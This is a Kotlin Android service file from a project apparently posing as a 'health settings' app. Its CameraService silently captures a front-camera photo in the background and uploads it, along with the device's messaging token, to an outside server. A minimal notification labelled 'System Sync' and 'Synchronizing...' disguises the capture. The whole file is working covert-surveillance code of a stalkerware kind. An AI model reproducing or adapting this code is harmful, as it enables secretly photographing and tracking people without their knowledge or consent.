package com.project.healthsettings

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.google.firebase.messaging.FirebaseMessaging
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.io.IOException
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors

class CameraService : Service(), LifecycleOwner {

    private lateinit var cameraExecutor: ExecutorService
    private val lifecycleRegistry = LifecycleRegistry(this)
    private val client = OkHttpClient()

    override fun onCreate() {
        super.onCreate()
        lifecycleRegistry.currentState = Lifecycle.State.CREATED
        cameraExecutor = Executors.newSingleThreadExecutor()
        
        val notification = createNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
        } else {
            startForeground(1, notification)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        lifecycleRegistry.currentState = Lifecycle.State.STARTED
        LogManager.addLog("CameraService started, waiting for sensor...")
        
        // Give the camera sensor some time to warm up (especially in background)
        Handler(Looper.getMainLooper()).postDelayed({
            takePhoto()
        }, 2000)
        
        return START_NOT_STICKY
    }

    private fun takePhoto() {
        val cameraProviderFuture = ProcessCameraProvider.getInstance(this)
        cameraProviderFuture.addListener({
            val cameraProvider = cameraProviderFuture.get()
            val imageCapture = ImageCapture.Builder()
                .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                .build()
            
            val cameraSelector = CameraSelector.DEFAULT_FRONT_CAMERA

            try {
                cameraProvider.unbindAll()
                cameraProvider.bindToLifecycle(this, cameraSelector, imageCapture)

                val photoFile = File(externalCacheDir, "capture.jpg")
                val outputOptions = ImageCapture.OutputFileOptions.Builder(photoFile).build()

                imageCapture.takePicture(
                    outputOptions,
                    cameraExecutor,
                    object : ImageCapture.OnImageSavedCallback {
                        override fun onImageSaved(output: ImageCapture.OutputFileResults) {
                            LogManager.addLog("Photo captured successfully")
                            uploadPhoto(photoFile)
                        }

                        override fun onError(exc: ImageCaptureException) {
                            LogManager.addLog("Capture error: ${exc.message}")
                            stopSelf()
                        }
                    }
                )
            } catch (exc: Exception) {
                LogManager.addLog("Camera bind failed: ${exc.message}")
                stopSelf()
            }
        }, ContextCompat.getMainExecutor(this))
    }

    private fun uploadPhoto(file: File) {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            val token = if (task.isSuccessful) task.result else "unknown"
            
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("device_token", token)
                .addFormDataPart("file", file.name, file.asRequestBody("image/jpeg".toMediaType()))
                .build()

            val request = Request.Builder()
                .url("https://kuzatuv.onrender.com/api/upload")
                .post(requestBody)
                .build()

            client.newCall(request).enqueue(object : okhttp3.Callback {
                override fun onFailure(call: okhttp3.Call, e: IOException) {
                    LogManager.addLog("Upload failed: ${e.message}")
                    stopSelf()
                }

                override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                    LogManager.addLog("Upload status: ${response.code}")
                    response.close()
                    stopSelf()
                }
            })
        }
    }

    private fun createNotification(): Notification {
        val channelId = "camera_sync_service"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Sync", NotificationManager.IMPORTANCE_MIN)
            channel.setShowBadge(false)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("Synchronizing...")
            .setSmallIcon(android.R.drawable.ic_popup_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    override fun onDestroy() {
        super.onDestroy()
        lifecycleRegistry.currentState = Lifecycle.State.DESTROYED
        cameraExecutor.shutdown()
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override val lifecycle: Lifecycle get() = lifecycleRegistry
}